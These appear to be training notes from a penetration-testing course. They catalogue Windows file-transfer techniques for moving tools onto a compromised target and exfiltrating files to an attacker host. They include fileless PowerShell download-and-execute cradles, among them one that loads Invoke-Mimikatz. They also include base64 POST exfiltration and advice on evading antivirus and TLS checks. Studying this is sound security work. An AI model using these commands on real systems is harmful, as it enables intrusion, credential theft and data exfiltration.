# Windows File Transfer Methods

> **Module:** HTB Academy — File Transfers (CPTS Path)  
> **Goal:** Transfer tools to a Windows target (Download) and pull sensitive files back to the attack host (Upload) using built-in Windows utilities.

---

## 1. Key Concepts

* **Why Multiple Methods Matter:** Firewalls block specific ports (like FTP `21` or SMB `445`), web proxies block sites like GitHub, and Antivirus/EDR detects files saved to disk. Knowing multiple protocols gives you reliable backup options.
* **Fileless Execution:** Running scripts directly in memory (RAM) without saving them to the hard drive (`C:\`) to bypass Antivirus detection (e.g., PowerShell `IEX` cradles or the Astaroth APT chain using `WMIC`, `Bitsadmin`, `Certutil`, and `Regsvr32`).

---

## 2. Download Operations (Attack Host -> Windows Target)

### A. SMB Transfer (TCP Port 445) — Fastest Method
* **Attack Host (Start SMB Share):**
  ```bash
  sudo impacket-smbserver share -smb2support /tmp/smbshare
  ```
* **Windows Target (`cmd.exe`):**
  ```cmd
  copy \\<ATTACK_IP>\share\nc.exe
  ```
* **If Guest Access is Blocked (Use Credentials):**
  ```bash
  # Attack Host:
  sudo impacket-smbserver share -smb2support /tmp/smbshare -user test -password test
  ```
  ```cmd
  # Windows Target:
  net use n: \\<ATTACK_IP>\share /user:test test
  copy n:\nc.exe
  ```

### B. PowerShell Web Downloads (HTTP / HTTPS)
* **Save File to Disk (`DownloadFile`):**
  ```powershell
  (New-Object Net.WebClient).DownloadFile('http://<ATTACK_IP>/PowerView.ps1', 'C:\Users\Public\PowerView.ps1')
  ```
* **Using `Invoke-WebRequest` (`iwr`):**
  ```powershell
  Invoke-WebRequest http://<ATTACK_IP>/PowerView.ps1 -OutFile C:\Users\Public\PowerView.ps1
  ```
* **Fileless Execution in Memory (`IEX`):**
  ```powershell
  IEX (New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/Invoke-Mimikatz.ps1')
  ```
* **Common Error Bypasses:**
  * *IE First-Launch Error:* Add `-UseBasicParsing` to `Invoke-WebRequest`.
  * *Untrusted SSL/TLS Certificate:* Run `[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}` first.

### C. Base64 Copy & Paste (No Network Required)
* **Attack Host (Encode & Check Hash):**
  ```bash
  md5sum id_rsa
  cat id_rsa | base64 -w 0; echo
  ```
* **Windows Target (Decode & Verify Hash):**
  ```powershell
  [IO.File]::WriteAllBytes("C:\Users\Public\id_rsa", [Convert]::FromBase64String("<BASE64_STRING>"))
  Get-FileHash C:\Users\Public\id_rsa -Algorithm md5
  ```
* **Limitation:** `cmd.exe` has a maximum string limit of **8,191 characters**.

### D. FTP Download (TCP Port 21)
* **Attack Host (Start FTP Server):**
  ```bash
  sudo python3 -m pyftpdlib --port 21
  ```
* **Windows Target (Non-Interactive Shell Scripted FTP):**
  ```cmd
  echo open <ATTACK_IP> > ftpcommand.txt
  echo USER anonymous >> ftpcommand.txt
  echo binary >> ftpcommand.txt
  echo GET file.txt >> ftpcommand.txt
  echo bye >> ftpcommand.txt
  ftp -v -n -s:ftpcommand.txt
  ```

---

## 3. Upload Operations (Windows Target -> Attack Host)

### A. Base64 Encode & Decode
* **Windows Target (Encode File):**
  ```powershell
  [Convert]::ToBase64String((Get-Content -path "C:\Windows\System32\drivers\etc\hosts" -Encoding byte))
  ```
* **Attack Host (Decode File):**
  ```bash
  echo "<BASE64_STRING>" | base64 -d > hosts
  ```

### B. PowerShell Web Upload (`uploadserver` / Netcat)
* **Attack Host (Start HTTP Upload Server):**
  ```bash
  pip3 install uploadserver
  python3 -m uploadserver
  ```
* **Windows Target (Upload via `PSUpload.ps1`):**
  ```powershell
  IEX(New-Object Net.WebClient).DownloadString('http://<ATTACK_IP>/PSUpload.ps1')
  Invoke-FileUpload -Uri http://<ATTACK_IP>:8000/upload -File C:\Windows\System32\drivers\etc\hosts
  ```
* **Alternative POST Upload to Netcat (`nc -lvnp 8000`):**
  ```powershell
  $b64 = [System.convert]::ToBase64String((Get-Content -Path 'C:\Windows\System32\drivers\etc\hosts' -Encoding Byte))
  Invoke-WebRequest -Uri http://<ATTACK_IP>:8000/ -Method POST -Body $b64
  ```

### C. WebDAV — SMB Over HTTP (TCP Port 80)
* **Use Case:** Bypasses outbound SMB (`445`) firewall blocks by falling back to HTTP (`80`).
* **Attack Host (Start WebDAV Server):**
  ```bash
  sudo pip3 install wsgidav cheroot
  sudo wsgidav --host=0.0.0.0 --port=80 --root=/tmp --auth=anonymous
  ```
* **Windows Target (Upload via `DavWWWRoot`):**
  ```cmd
  copy C:\Users\john\Desktop\SourceCode.zip \\<ATTACK_IP>\DavWWWRoot\
  ```

### D. FTP Upload (TCP Port 21)
* **Attack Host (Start Writable FTP Server):**
  ```bash
  sudo python3 -m pyftpdlib --port 21 --write
  ```
* **Windows Target (PowerShell Upload):**
  ```powershell
  (New-Object Net.WebClient).UploadFile('ftp://<ATTACK_IP>/ftp-hosts', 'C:\Windows\System32\drivers\etc\hosts')
  ```

---

## 4. Quick Decision Matrix

| Scenario / Constraint | Recommended Method |
| :--- | :--- |
| Outbound SMB (`445`) is allowed | `impacket-smbserver` + Windows `copy` |
| SMB (`445`) is blocked, HTTP (`80`) is open | PowerShell `DownloadFile` / `iwr` or WebDAV (`wsgidav`) |
| Antivirus blocks files written to disk | Fileless execution via `IEX` + `DownloadString` |
| All network ports are blocked (small files) | Base64 encode/decode via terminal copy-paste |
